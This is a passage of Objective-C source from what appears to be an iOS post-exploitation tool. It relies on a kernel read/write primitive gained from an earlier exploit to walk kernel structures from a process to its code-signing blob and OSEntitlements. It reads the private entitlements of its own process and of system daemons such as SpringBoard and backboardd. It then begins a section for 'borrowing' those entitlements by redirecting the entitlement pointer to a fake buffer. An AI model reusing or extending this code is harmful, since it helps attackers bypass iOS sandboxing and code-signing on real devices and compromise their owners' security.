        result[@"error"] = @"probe deadline/budget exceeded";
        return result;
    }
    uint8_t rBytes[KREHOReadOnlySize];
    if (!KREHORead(R.access, rBytes, sizeof(rBytes))) {
        result[@"error"] = @"OSEintitlementsReadOnly read failed";
        return result;
    }
    uint64_t ownerRaw = *(uint64_t *)(rBytes + 0x00);
    uint64_t derStartA = *(uint64_t *)(rBytes + 0x30);
    uint64_t derEndA = *(uint64_t *)(rBytes + 0x38);
    uint64_t legDerStartA = *(uint64_t *)(rBytes + 0xB0);
    uint64_t legDerEndA = *(uint64_t *)(rBytes + 0xB8);
    uint64_t ceCtxPtrA = *(uint64_t *)(rBytes + 0xD0);
    uint64_t identityA = *(uint64_t *)(rBytes + 0xD8);
    uint64_t blobA = *(uint64_t *)(rBytes + 0xE0);
    uint8_t bool0 = rBytes[0xE8];
    uint8_t bool1 = rBytes[0xE9];
    uint8_t managed = rBytes[0x40];

    result[@"owner_raw"] = KREHOHex(ownerRaw);
    result[@"der_start_raw"] = KREHOHex(derStartA);
    result[@"der_end_raw"] = KREHOHex(derEndA);
    result[@"legacy_der_start_raw"] = KREHOHex(legDerStartA);
    result[@"legacy_der_end_raw"] = KREHOHex(legDerEndA);
    result[@"ce_context_ptr_raw"] = KREHOHex(ceCtxPtrA);
    result[@"identity_raw"] = KREHOHex(identityA);
    result[@"blob_e0_raw"] = KREHOHex(blobA);
    result[@"bool_e8"] = @(bool0);
    result[@"bool_e9"] = @(bool1);
    result[@"managed"] = @(managed);
    if (logDetails) {
        KREHostedEmit(log,
            @"R layout: owner=0x%016llx der=0x%016llx..0x%016llx legacy_der=0x%016llx..0x%016llx ce_ctx=0x%016llx identity=0x%016llx blob_e0=0x%016llx managed=%u bools=%u/%u",
            ownerRaw, derStartA, derEndA, legDerStartA, legDerEndA,
            ceCtxPtrA, identityA, blobA, (unsigned)managed,
            (unsigned)bool0, (unsigned)bool1);
    }

    NSMutableArray<NSData *> *entitlementBlobs = [NSMutableArray array];

    KREHOPointer derStart = {0}, derEnd = {0};
    if (KREHODecodePointer(derStartA, &derStart) &&
        KREHODecodePointer(derEndA, &derEnd) &&
        derEnd.canonical > derStart.canonical &&
        derEnd.canonical - derStart.canonical <= 0x10000) {
        size_t length = (size_t)(derEnd.canonical - derStart.canonical);
        NSData *der = KREHOReadData(derStart.access, length);
        result[@"der_length"] = @(length);
        if (der) {
            [entitlementBlobs addObject:der];
            result[@"der_has_hosting_key"] =
                @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            if (logDetails) {
                KREHostedEmit(log,
                    @"R CEQueryContext DER: 0x%llx..0x%llx (%zu bytes) hostingKey=%d prefix=%@",
                    derStart.canonical, derEnd.canonical, length,
                    KREHODataContainsKey(der, KREHOWindowHostingEntitlement),
                    [[der subdataWithRange:NSMakeRange(0,
                        MIN((NSUInteger)24, der.length))] description]);
            }
        }
    } else {
        result[@"der_length"] = @0;
    }

    KREHOPointer legStart = {0}, legEnd = {0};
    if (KREHODecodePointer(legDerStartA, &legStart) &&
        KREHODecodePointer(legDerEndA, &legEnd) &&
        legEnd.canonical > legStart.canonical &&
        legEnd.canonical - legStart.canonical <= 0x10000 &&
        legStart.canonical != derStart.canonical) {
        size_t length = (size_t)(legEnd.canonical - legStart.canonical);
        NSData *der = KREHOReadData(legStart.access, length);
        result[@"legacy_der_length"] = @(length);
        if (der) {
            [entitlementBlobs addObject:der];
            result[@"legacy_der_has_hosting_key"] =
                @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            if (logDetails) {
                KREHostedEmit(log,
                    @"R legacy _CEContext DER: 0x%llx..0x%llx (%zu bytes) hostingKey=%d",
                    legStart.canonical, legEnd.canonical, length,
                    KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
            }
        }
    }

    KREHOPointer blobPtr = {0};
    if (KREHODecodePointer(blobA, &blobPtr)) {
        uint8_t head[8];
        if (KREHORead(blobPtr.access, head, sizeof(head))) {
            uint32_t magic = KREHOBe32(head);
            uint32_t length = KREHOBe32(head + 4);
            result[@"blob_e0_magic"] = KREHOHex(magic);
            result[@"blob_e0_length"] = @(length);
            if ((magic == 0xfade7171 || magic == 0xfade7172) &&
                length >= 8 && length <= 0x10000) {
                NSData *blob = KREHOReadData(blobPtr.access, length);
                if (blob) {
                    NSData *payload = [blob subdataWithRange:
                        NSMakeRange(8, blob.length - 8)];
                    [entitlementBlobs addObject:payload];
                    result[@"blob_e0_has_hosting_key"] =
                        @(KREHODataContainsKey(payload,
                                               KREHOWindowHostingEntitlement));
                    if (magic == 0xfade7171) {
                        NSString *xml = [[NSString alloc] initWithData:payload
                            encoding:NSUTF8StringEncoding];
                        if (xml) result[@"blob_e0_xml"] = xml;
                    }
                    if (logDetails) {
                        NSString *xmlPreview = @"";
                        if (magic == 0xfade7171) {
                            NSString *xmlString = [[NSString alloc]
                                initWithData:payload
                                    encoding:NSUTF8StringEncoding];
                            if (xmlString.length) {
                                xmlPreview = [@" xml=" stringByAppendingString:
                                    [xmlString substringToIndex:
                                        MIN((NSUInteger)160, xmlString.length)]];
                            }
                        }
                        KREHostedEmit(log,
                            @"R+0xE0 blob: ptr=0x%llx magic=0x%08x len=%u hostingKey=%d%@",
                            blobPtr.canonical, magic, length,
                            KREHODataContainsKey(payload,
                                KREHOWindowHostingEntitlement),
                            xmlPreview);
                    }
                }
            }
        }
    }

    KREHOPointer identity = {0};
    if (KREHODecodePointer(identityA, &identity)) {
        NSString *identityString = KREHOReadCString(identity.access, 128);
        if (identityString.length) result[@"identity"] = identityString;
        if (logDetails && identityString.length) {
            KREHostedEmit(log, @"R identity: %@", identityString);
        }
    }

    NSMutableDictionary<NSString *, NSNumber *> *keyPresence =
        [NSMutableDictionary dictionary];
    for (NSString *key in KREHORelevantEntitlementKeys()) {
        if (KREHOProbeAborted()) break;
        BOOL present = NO;
        for (NSData *blob in entitlementBlobs) {
            if (KREHODataContainsKey(blob, key)) {
                present = YES;
                break;
            }
        }
        keyPresence[key] = @(present);
    }
    result[@"entitlement_keys"] = keyPresence;
    BOOL hasKey =
        [keyPresence[KREHOWindowHostingEntitlement] boolValue];
    result[@"has_hosting_key"] = @(hasKey);
    if (logDetails) {
        KREHostedEmit(log,
            @"R relevant keys: hosting=%d displayable=%d secureMode=%d backboard=%d no_sandbox=%d platform=%d jetsam=%d memorystatus=%d hid=%d",
            [keyPresence[@"com.apple.springboard.accessibility-window-hosting"] boolValue],
            [keyPresence[@"com.apple.QuartzCore.displayable-context"] boolValue],
            [keyPresence[@"com.apple.QuartzCore.secure-mode"] boolValue],
            [keyPresence[@"com.apple.backboard.client"] boolValue],
            [keyPresence[@"com.apple.private.security.no-sandbox"] boolValue],
            [keyPresence[@"platform-application"] boolValue],
            [keyPresence[@"com.apple.private.kernel.jetsam"] boolValue],
            [keyPresence[@"com.apple.private.memorystatus"] boolValue],
            [keyPresence[@"com.apple.private.hid.client.event-dispatch"] boolValue]);
    }
    return result;
}

// Compact one-line summary of the relevant entitlement keys found in a
// KREHOProbePID result (probe[@"readonly"][@"entitlement_keys"]).
static NSString *KREHOKeySummary(NSDictionary *probe) {
    if (![probe isKindOfClass:NSDictionary.class]) return @"keys=?";
    NSDictionary *readonly = probe[@"readonly"];
    if (![readonly isKindOfClass:NSDictionary.class]) return @"keys=?";
    NSDictionary *keys = readonly[@"entitlement_keys"];
    if (![keys isKindOfClass:NSDictionary.class]) return @"keys=?";
    return [NSString stringWithFormat:
        @"keys[hosting=%d displayable=%d secure=%d backboard=%d no_sandbox=%d platform=%d jetsam=%d memorystatus=%d hid=%d]",
        [keys[@"com.apple.springboard.accessibility-window-hosting"] boolValue],
        [keys[@"com.apple.QuartzCore.displayable-context"] boolValue],
        [keys[@"com.apple.QuartzCore.secure-mode"] boolValue],
        [keys[@"com.apple.backboard.client"] boolValue],
        [keys[@"com.apple.private.security.no-sandbox"] boolValue],
        [keys[@"platform-application"] boolValue],
        [keys[@"com.apple.private.kernel.jetsam"] boolValue],
        [keys[@"com.apple.private.memorystatus"] boolValue],
        [keys[@"com.apple.private.hid.client.event-dispatch"] boolValue]];
}

// ---------------------------------------------------------------------------
// Process-level probe
// ---------------------------------------------------------------------------

static NSDictionary<NSString *, id> *KREHOProbePIDInner(
    NSString *processName, pid_t pid, uint64_t procCanonicalHint,
    uint64_t procAccessHint, KRELogBlock log, BOOL logDetails,
    KREHOCSBlobInfo *outBlobInfo, KREHOChain *outChain) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    result[@"name"] = processName ?: @"?";
    result[@"pid"] = @(pid);
    if (KREHOProbeAborted()) {
        result[@"error"] = @"probe deadline/budget exceeded";
        return result;
    }
    if (pid <= 0 || pid > 99999) {
        result[@"error"] = @"invalid pid";
        return result;
    }

    KREHOPointer proc;
    if (procCanonicalHint && procAccessHint) {
        proc.raw = procAccessHint;
        proc.canonical = procCanonicalHint;
        proc.access = procAccessHint;
    } else {
        if (logDetails) {
            KREHostedEmit(log, @"[%@ pid=%d] step 2/7: resolve proc",
                          processName ?: @"?", pid);
        }
        uint64_t procAddress = 0;
        NSString *resolveError = nil;
        if (!RCDemoResolveProcByPID(pid, &procAddress, &resolveError) ||
            !KREHODecodePointer(procAddress, &proc)) {
            result[@"error"] = [NSString stringWithFormat:
                @"proc resolution failed: %@", resolveError ?: @"unknown"];
            if (logDetails) {
                KREHostedEmit(log, @"[%@ pid=%d] step 2/7 failed: %@",
                              processName ?: @"?", pid, result[@"error"]);
            }
            return result;
        }
    }
    result[@"proc"] = KREHOHex(proc.canonical);
    if (logDetails) {
        KREHostedEmit(log, @"[%@ pid=%d] step 2/7: proc=%@",
                      processName ?: @"?", pid, KREHOHex(proc.canonical));
    }

    KREHOChain chain;
    NSString *chainError = nil;
    if (KREHOProbeAborted()) {
        result[@"error"] = @"probe deadline/budget exceeded";
        return result;
    }
    if (!KREHOResolveProcChain(proc, &chain, &chainError,
                               logDetails ? log : NULL)) {
        result[@"error"] = chainError ?: @"chain resolution failed";
        if (logDetails) {
            KREHostedEmit(log, @"[%@ pid=%d] cs_blob chain failed: %@",
                          processName ?: @"?", pid, result[@"error"]);
        }
        return result;
    }
    if (chainError.length && logDetails) {
        KREHostedEmit(log, @"[%@ pid=%d] warning: %@",
                      processName ?: @"?", pid, chainError);
    }
    result[@"p_textvp"] = KREHOHex(chain.textVp.canonical);
    result[@"vnode"] = KREHOHex(chain.vnode.canonical);
    result[@"vnode_ubcinfo_offset"] = @(chain.vnodeUbcInfoOffset);
    result[@"ubc_info"] = KREHOHex(chain.ubcInfo.canonical);
    result[@"ubc_info_cs_blobs_offset"] = @(chain.ubcInfoCsBlobsOffset);
    result[@"cs_blob"] = KREHOHex(chain.csBlob.canonical);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@ pid=%d] proc=%@ p_textvp=%@ vnode=%@ (ubc_info@+0x%x) ubc_info=%@ (cs_blobs@+0x%x) cs_blob=%@",
            processName ?: @"?", pid, KREHOHex(proc.canonical),
            KREHOHex(chain.textVp.canonical), KREHOHex(chain.vnode.canonical),
            chain.vnodeUbcInfoOffset, KREHOHex(chain.ubcInfo.canonical),
            chain.ubcInfoCsBlobsOffset, KREHOHex(chain.csBlob.canonical));
    }

    KREHOCSBlobInfo info;
    NSData *superblob = nil, *xml = nil, *der = nil;
    NSString *inspectError = nil;
    if (KREHOProbeAborted()) {
        result[@"error"] = @"probe deadline/budget exceeded";
        return result;
    }
    if (logDetails) {
        KREHostedEmit(log, @"[%@ pid=%d] step 6/7: inspect cs_blob",
                      processName ?: @"?", pid);
    }
    if (!KREHOInspectCSBlob(&chain, &info, &superblob, &xml, &der,
                            &inspectError, logDetails ? log : NULL)) {
        result[@"error"] = inspectError ?: @"cs_blob inspection failed";
        if (logDetails) {
            KREHostedEmit(log, @"[%@ pid=%d] cs_blob inspection failed: %@",
                          processName ?: @"?", pid, result[@"error"]);
        }
        return result;
    }
    if (outBlobInfo) *outBlobInfo = info;
    if (outChain) *outChain = chain;

    result[@"cs_blob_mem_kaddr_field_offset"] = @(info.memKaddrFieldOffset);
    result[@"cs_blob_mem_kaddr"] = KREHOHex(info.memKaddr.canonical);
    result[@"cs_blob_superblob_length"] = @(info.superblobLength);
    result[@"cs_blob_xml_field_offset"] = @(info.xmlBlobFieldOffset);
    result[@"cs_blob_der_field_offset"] = @(info.derBlobFieldOffset);
    result[@"cs_blob_cd_field_offset"] = @(info.cdBlobFieldOffset);
    if (xml.length) {
        NSString *xmlString = [[NSString alloc] initWithData:xml
                                                     encoding:NSUTF8StringEncoding];
        result[@"cs_blob_xml_length"] = @(xml.length);
        if (xmlString) result[@"cs_blob_xml"] = xmlString;
    }
    if (der.length) {
        result[@"cs_blob_der_length"] = @(der.length);
        result[@"cs_blob_der_has_hosting_key"] =
            @(KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
    }
    result[@"cs_blob_entitlements_field_offset"] =
        @(info.csbEntitlementsFieldOffset);
    result[@"has_osentitlements"] = @(info.entitlements.valid);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@] cs_blob offsets: mem_kaddr@+0x%x=%@ len=%u xml@+0x%x der@+0x%x cd@+0x%x entitlements@+0x%x",
            processName ?: @"?", info.memKaddrFieldOffset,
            KREHOHex(info.memKaddr.canonical), info.superblobLength,
            info.xmlBlobFieldOffset, info.derBlobFieldOffset,
            info.cdBlobFieldOffset, info.csbEntitlementsFieldOffset);
        if (xml.length) {
            NSString *xmlString = [[NSString alloc] initWithData:xml
                                                         encoding:NSUTF8StringEncoding];
            NSString *preview = KREHostedOneLine(xmlString ?: @"(non-utf8)");
            if (preview.length > 1200) {
                preview = [[preview substringToIndex:1200]
                    stringByAppendingString:@"...(truncated)"];
            }
            KREHostedEmit(log,
                @"[%@] signature XML entitlements (%lu bytes): %@",
                processName ?: @"?", (unsigned long)xml.length, preview);
        } else {
            KREHostedEmit(log, @"[%@] signature has no XML entitlements blob",
                          processName ?: @"?");
        }
        if (der.length) {
            KREHostedEmit(log,
                @"[%@] signature DER entitlements: %lu bytes hostingKey=%d",
                processName ?: @"?", (unsigned long)der.length,
                KREHODataContainsKey(der, KREHOWindowHostingEntitlement));
        }
    }

    if (!info.entitlements.valid) {
        result[@"error"] = @"OSEntitlements object not found in cs_blob";
        if (logDetails) {
            KREHostedEmit(log,
                @"[%@] OSEntitlements object not found (cs_blob may have no entitlements or layout differs)",
                processName ?: @"?");
        }
        return result;
    }
    result[@"H"] = KREHOHex(info.entitlements.H.canonical);
    result[@"R"] = KREHOHex(info.entitlements.R.canonical);
    result[@"H_readonly_raw"] = KREHOHex(info.entitlements.hReadOnlyRaw);
    result[@"H_owner_raw"] = KREHOHex(info.entitlements.ownerRaw);
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@] step 6/7: OSEntitlements H=%@ R=%@ (H+0x%x raw=%@ R->owner=%@)",
            processName ?: @"?", KREHOHex(info.entitlements.H.canonical),
            KREHOHex(info.entitlements.R.canonical),
            info.entitlements.hReadOnlyFieldOffset,
            KREHOHex(info.entitlements.hReadOnlyRaw),
            KREHOHex(info.entitlements.ownerRaw));
        KREHostedEmit(log,
            @"[%@] step 6/7: read OSEntitlementsReadOnly @0x%016llx (0x%x bytes)",
            processName ?: @"?", info.entitlements.R.access,
            KREHOReadOnlySize);
    }
    if (KREHOProbeAborted()) {
        result[@"error"] = @"probe deadline/budget exceeded";
        return result;
    }
    NSDictionary *rInfo = KREHOInspectReadOnly(info.entitlements.R, log,
                                               logDetails);
    result[@"readonly"] = rInfo;
    result[@"has_hosting_key"] = rInfo[@"has_hosting_key"] ?: @NO;
    if (logDetails) {
        KREHostedEmit(log,
            @"[%@] step 6/7 done: R owner=%@ der_len=%@ blob_e0_len=%@ has_hosting_key=%d %@",
            processName ?: @"?", rInfo[@"owner_raw"] ?: @"-",
            rInfo[@"der_length"] ?: @0, rInfo[@"blob_e0_length"] ?: @0,
            [rInfo[@"has_hosting_key"] boolValue] ? 1 : 0,
            KREHOKeySummary(result));
    }
    return result;
}

static NSDictionary<NSString *, id> *KREHOProbePID(
    NSString *processName, pid_t pid, uint64_t procCanonicalHint,
    uint64_t procAccessHint, KRELogBlock log, BOOL logDetails,
    KREHOCSBlobInfo *outBlobInfo, KREHOChain *outChain) {
    @try {
        return KREHOProbePIDInner(processName, pid, procCanonicalHint,
                                  procAccessHint, log, logDetails,
                                  outBlobInfo, outChain);
    } @catch (NSException *exception) {
        NSString *message = [NSString stringWithFormat:
            @"probe exception %@: %@", exception.name,
            exception.reason ?: @"(no reason)"];
        if (logDetails) {
            KREHostedEmit(log, @"[%@ pid=%d] %@", processName ?: @"?", pid,
                          message);
        }
        return @{@"name": processName ?: @"?", @"pid": @(pid),
                 @"error": message};
    }
}

static NSDictionary<NSString *, id> *KREHOProbeSelf(KRELogBlock log,
                                                    BOOL logDetails,
                                                    KREHOCSBlobInfo *outInfo,
                                                    KREHOChain *outChain,
                                                    NSString **error) {
    if (!krw_is_ready()) {
        if (error) *error = @"KRW is not initialized";
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        if (error) *error = @"Duo layout is not resolved";
        return nil;
    }
    NSDictionary *selfInfo = KREHOProbePID(@"self", getpid(), 0, 0, log,
                                           logDetails, outInfo, outChain);
    if (![selfInfo[@"has_osentitlements"] boolValue]) {
        if (error) *error = selfInfo[@"error"] ?: @"self OSEntitlements not found";
    }
    return selfInfo;
}

// ---------------------------------------------------------------------------
// Public probe
// ---------------------------------------------------------------------------

NSDictionary<NSString *, id> *KREEntitlementProbe(KRELogBlock log,
                                                  NSString **error) {
    if (error) *error = nil;
    // The first line is always written (fsynced + mirrored to krw-engine.log)
    // BEFORE any readiness/layout check so a crash or refusal still leaves
    // evidence in both log files and on screen.
    KREHostedEmit(log,
        @"=== Entitlement probe (self only, read-only) begin pid=%d krw_ready=%d home=%@ log=%@ ===",
        getpid(), krw_is_ready() ? 1 : 0, NSHomeDirectory(),
        KREHostedLogPath());
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    result[@"scope"] = @"self_only";
    result[@"log_path"] = KREHostedLogPath();
    result[@"home_path"] = NSHomeDirectory();
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        result[@"error"] = message;
        KREHostedEmit(log, @"probe refused: %@", message);
        KREHostedEmit(log,
            @"=== Entitlement probe (self only) end (refused) ===");
        return result;
    }

    const NSTimeInterval probeStart = KREHOMonotonicNow();
    KREHOSetProbeDeadline(5.0);
    @try {
        KREHostedEmit(log,
            @"step 1/7: csops self (cs_flags + CS_OPS_ENTITLEMENTS_BLOB, initial=64KiB max=%u)",
            (unsigned)KREHOMaxCSOpsEntitlementsSize);
        uint32_t csFlags = KREHOCSOPSStatusFlags(getpid());
        int csopsRC = 0, csopsErrno = 0;
        NSString *selfXML = KREHOCSOPSEntitlementsXML(getpid(), &csopsRC,
                                                     &csopsErrno);
        BOOL csopsKey =
            [selfXML containsString:KREHOWindowHostingEntitlement];
        KREHostedEmit(log,
            @"step 1/7 done: cs_flags=0x%08x rc=%d errno=%d xml_len=%lu hostingKey=%d",
            csFlags, csopsRC, csopsErrno, (unsigned long)selfXML.length,
            csopsKey ? 1 : 0);
        if (selfXML.length) {
            KREHostedEmit(log, @"csops self XML: %@",
                          KREHostedOneLine([selfXML substringToIndex:
                              MIN((NSUInteger)800, selfXML.length)]));
        }
        result[@"cs_flags"] = @(csFlags);
        result[@"csops_entitlements_rc"] = @(csopsRC);
        result[@"csops_entitlements_errno"] = @(csopsErrno);
        result[@"csops_xml"] = selfXML ?: @"";

        if (KREHOProbeAborted()) {
            NSString *message = KREHOProbeTimedOut() ?
                @"probe deadline exceeded (5s) before self chain" :
                @"probe read budget exceeded before self chain";
            if (error) *error = message;
            result[@"error"] = message;
            KREHostedEmit(log, @"probe aborted after step 1/7: %@",
                          message);
        } else {
            KREHostedEmit(log,
                @"step 2/7: resolve self proc -> p_textvp -> vnode -> ubc_info -> cs_blob -> OSEntitlements H/R (no process snapshot, no donor scan)");
            NSString *probeError = nil;
            KREHOCSBlobInfo selfBlob;
            KREHOChain selfChain;
            memset(&selfBlob, 0, sizeof(selfBlob));
            memset(&selfChain, 0, sizeof(selfChain));
            NSDictionary *selfProbe = KREHOProbeSelf(log, YES, &selfBlob,
                                                      &selfChain, &probeError);
            result[@"self_probe"] = selfProbe ?: @{};
            if (KREHOProbeAborted()) {
                NSString *message = KREHOProbeTimedOut() ?
                    @"probe deadline exceeded (5s) during self chain" :
                    @"probe read budget exceeded during self chain";
                if (error) *error = message;
                result[@"error"] = message;
                KREHostedEmit(log,
                    @"probe aborted during self chain: %@ (calls=%lu bytes=%llu)",
                    message, (unsigned long)tKREHOProbeReadCalls,
                    (unsigned long long)tKREHOProbeReadBytes);
            } else if (!selfProbe) {
                NSString *message = probeError ?: @"self probe failed";
                if (error) *error = message;
                result[@"error"] = message;
                KREHostedEmit(log, @"self probe failed: %@", message);
            } else if (![selfProbe[@"has_osentitlements"] boolValue]) {
                NSString *message = selfProbe[@"error"] ?:
                    @"self OSEntitlements object not found";
                if (error) *error = message;
                result[@"error"] = message;
                KREHostedEmit(log, @"self probe incomplete: %@", message);
            } else {
                result[@"self_H"] = selfProbe[@"H"] ?: @"";
                result[@"self_R"] = selfProbe[@"R"] ?: @"";
                result[@"self_has_hosting_key"] =
                    selfProbe[@"has_hosting_key"] ?: @NO;
                KREHostedEmit(log,
                    @"step 6/7 done: self cs_blob=%@ H=%@ R=%@ has_hosting_key=%d",
                    selfProbe[@"cs_blob"] ?: @"-",
                    selfProbe[@"H"] ?: @"-", selfProbe[@"R"] ?: @"-",
                    [selfProbe[@"has_hosting_key"] boolValue] ? 1 : 0);
            }
        }

        if (KREHOProbeAborted()) {
            if (!result[@"error"]) {
                NSString *message = KREHOProbeTimedOut() ?
                    @"probe deadline exceeded (5s) before final csops" :
                    @"probe read budget exceeded before final csops";
                if (error) *error = message;
                result[@"error"] = message;
                KREHostedEmit(log, @"probe aborted: %@", message);
            }
        } else {
            KREHostedEmit(log,
                @"step 7/7: csops self CS_OPS_ENTITLEMENTS_BLOB after self probe");
            int finalRC = 0, finalErrno = 0;
            NSString *finalXML = KREHOCSOPSEntitlementsXML(getpid(), &finalRC,
                                                          &finalErrno);
            BOOL finalKey =
                [finalXML containsString:KREHOWindowHostingEntitlement];
            result[@"csops_xml_after"] = finalXML ?: @"";
            result[@"csops_after_rc"] = @(finalRC);
            result[@"csops_after_errno"] = @(finalErrno);
            KREHostedEmit(log,
                @"step 7/7 done: csops after rc=%d errno=%d xml_len=%lu hostingKey=%d",
                finalRC, finalErrno, (unsigned long)finalXML.length,
                finalKey ? 1 : 0);
            if (finalXML.length) {
                KREHostedEmit(log, @"csops self XML after: %@",
                              KREHostedOneLine([finalXML substringToIndex:
                                  MIN((NSUInteger)800, finalXML.length)]));
            }
        }
    } @catch (NSException *exception) {
        NSString *message = [NSString stringWithFormat:
            @"probe exception %@: %@", exception.name,
            exception.reason ?: @"(no reason)"];
        if (error) *error = message;
        result[@"error"] = message;
        result[@"exception"] = message;
        KREHostedEmit(log, @"probe FAILED (exception caught): %@", message);
    } @finally {
        result[@"timed_out"] = @(KREHOProbeTimedOut());
        result[@"budget_exceeded"] = @(KREHOProbeBudgetExceeded());
        result[@"read_calls"] = @(tKREHOProbeReadCalls);
        result[@"read_bytes"] = @(tKREHOProbeReadBytes);
        KREHOClearProbeDeadline();
    }
    KREHostedEmit(log,
        @"=== Entitlement probe (self only) end elapsed_ms=%.0f error=%@ ===",
        (KREHOMonotonicNow() - probeStart) * 1000.0,
        result[@"error"] ?: @"");
    return result;
}

NSDictionary<NSString *, id> *KREEntitlementProbeDonors(KRELogBlock log,
                                                        NSString **error) {
    if (error) *error = nil;
    KREHostedEmit(log,
        @"=== Donor probe (read-only) begin pid=%d krw_ready=%d home=%@ log=%@ ===",
        getpid(), krw_is_ready() ? 1 : 0, NSHomeDirectory(),
        KREHostedLogPath());
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    result[@"scope"] = @"donors";
    result[@"log_path"] = KREHostedLogPath();
    result[@"home_path"] = NSHomeDirectory();
    NSMutableArray<NSDictionary *> *donorProbes = [NSMutableArray array];
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        result[@"error"] = message;
        KREHostedEmit(log, @"donor probe refused: %@", message);
        KREHostedEmit(log, @"=== Donor probe end (refused) ===");
        return result;
    }

    const NSTimeInterval probeStart = KREHOMonotonicNow();
    KREHOSetProbeDeadline(10.0);
    @try {
        if (KREHOProbeAborted()) {
            result[@"error"] = @"probe deadline/budget exceeded";
            KREHostedEmit(log, @"donor probe aborted before snapshot");
        } else {
            NSString *listError = nil;
            KREHostedEmit(log, @"donor probe: snapshot processes begin");
            NSArray<NSDictionary<NSString *, id> *> *processes =
                KRESnapshotProcesses(&listError);
            if (!processes) {
                NSString *message = listError ?: @"process list failed";
                if (error) *error = message;
                result[@"error"] = message;
                KREHostedEmit(log, @"donor probe: process list failed: %@",
                              message);
            } else if (KREHOProbeAborted()) {
                result[@"error"] = @"probe deadline/budget exceeded";
                KREHostedEmit(log,
                    @"donor probe aborted after process snapshot (timeout/budget)");
            } else {
                KREHostedEmit(log, @"donor probe: process list ok count=%lu",
                              (unsigned long)processes.count);
                NSMutableDictionary<NSString *, NSNumber *> *pidByName =
                    [NSMutableDictionary dictionary];
                for (NSDictionary *process in processes) {
                    NSString *name = process[@"name"];
                    NSNumber *pid = process[@"pid"];
                    if (name.length && pid) pidByName[name] = pid;
                }
                NSArray<NSString *> *names = @[
                    @"assistivetouchd", @"AccessibilityUIServer", @"axassetsd",
                    @"SpringBoard", @"backboardd", @"Preferences",
                ];
                for (NSString *name in names) {
                    if (KREHOProbeAborted()) {
                        result[@"error"] = KREHOProbeTimedOut() ?
                            @"probe deadline exceeded (10s) during donor scan" :
                            @"probe read budget exceeded during donor scan";
                        KREHostedEmit(log,
                            @"donor probe aborted before %@ (timeout/budget)",
                            name);
                        break;
                    }
                    @try {
                        NSNumber *pidNumber = pidByName[name];
                        if (!pidNumber) {
                            [donorProbes addObject:@{@"name": name,
                                @"running": @NO}];
                            KREHostedEmit(log,
                                @"donor probe %@: not running", name);
                            continue;
                        }
                        NSDictionary *probe = KREHOProbePID(name,
                            pidNumber.intValue, 0, 0, log, NO, NULL, NULL);
                        int rc = 0, err = 0;
                        NSString *xml = KREHOCSOPSEntitlementsXML(
                            pidNumber.intValue, &rc, &err);
                        NSMutableDictionary *entry = [probe mutableCopy] ?:
                            [NSMutableDictionary dictionary];
                        entry[@"running"] = @YES;
                        entry[@"csops_rc"] = @(rc);
                        entry[@"csops_errno"] = @(err);
                        entry[@"csops_has_hosting_key"] =
                            @([xml containsString:
                                KREHOWindowHostingEntitlement]);
                        [donorProbes addObject:entry];
                        KREHostedEmit(log,
                            @"donor probe %@ pid=%d: hasH=%d hasKey=%d csopsKey=%d csops_rc=%d errno=%d H=%@ R=%@ %@",
                            name, pidNumber.intValue,
                            [probe[@"has_osentitlements"] boolValue],
                            [probe[@"has_hosting_key"] boolValue],
                            [entry[@"csops_has_hosting_key"] boolValue], rc,
                            err, probe[@"H"] ?: @"-", probe[@"R"] ?: @"-",
                            KREHOKeySummary(probe));
                    } @catch (NSException *exception) {
                        NSString *message = [NSString stringWithFormat:
                            @"donor %@ exception %@: %@", name,
                            exception.name,
                            exception.reason ?: @"(no reason)"];
                        [donorProbes addObject:@{@"name": name,
                            @"running": @YES, @"error": message}];
                        KREHostedEmit(log, @"donor probe %@: %@", name,
                                      message);
                    }
                }
            }
        }
    } @catch (NSException *exception) {
        NSString *message = [NSString stringWithFormat:
            @"donor probe exception %@: %@", exception.name,
            exception.reason ?: @"(no reason)"];
        if (error) *error = message;
        result[@"error"] = message;
        KREHostedEmit(log, @"donor probe FAILED (exception caught): %@",
                      message);
    } @finally {
        result[@"timed_out"] = @(KREHOProbeTimedOut());
        result[@"budget_exceeded"] = @(KREHOProbeBudgetExceeded());
        result[@"read_calls"] = @(tKREHOProbeReadCalls);
        result[@"read_bytes"] = @(tKREHOProbeReadBytes);
        KREHOClearProbeDeadline();
    }
    result[@"donor_probes"] = donorProbes;
    KREHostedEmit(log,
        @"=== Donor probe end elapsed_ms=%.0f error=%@ ===",
        (KREHOMonotonicNow() - probeStart) * 1000.0,
        result[@"error"] ?: @"");
    return result;
}

// ---------------------------------------------------------------------------
// Borrow entitlements (OSEntitlements->readOnly redirect)
// ---------------------------------------------------------------------------

static BOOL gKREHOEntitlementsPatched = NO;
static KREHOPointer gKREHOSelfH;
static uint64_t gKREHOSelfOriginalHReadOnlyRaw = 0;
static KREHOSelfEntitlements gKREHOSelfEntitlements;
static void *gKREHOFakeReadOnlyBuffer = NULL;
static size_t gKREHOFakeReadOnlyBufferSize = 0x4000;
static uint64_t gKREHOFakeReadOnlyAlias = 0;
static uint64_t gKREHOFakeReadOnlyPhysical = 0;
static NSString *gKREHODonorName = nil;
static NSNumber *gKREHODonorPID = nil;
static NSString *gKREHODonorKeySummary = nil;
static BOOL gKREHOPlatformGranted = NO;
static NSString *gKREHOOriginalXML = nil;
static NSString *gKREHOPatchedXML = nil;

static NSDictionary<NSString *, id> *KREHOBuildDonorList(
    NSString *requestedDonor, NSMutableArray<NSString *> *namesOut) {
    NSString *listError = nil;
    NSArray<NSDictionary<NSString *, id> *> *processes =
        KRESnapshotProcesses(&listError);
    if (!processes) return @{@"error": listError ?: @"process list failed"};
    NSMutableDictionary<NSString *, NSDictionary *> *byName =
        [NSMutableDictionary dictionary];
    for (NSDictionary *process in processes) {
        NSString *name = process[@"name"];
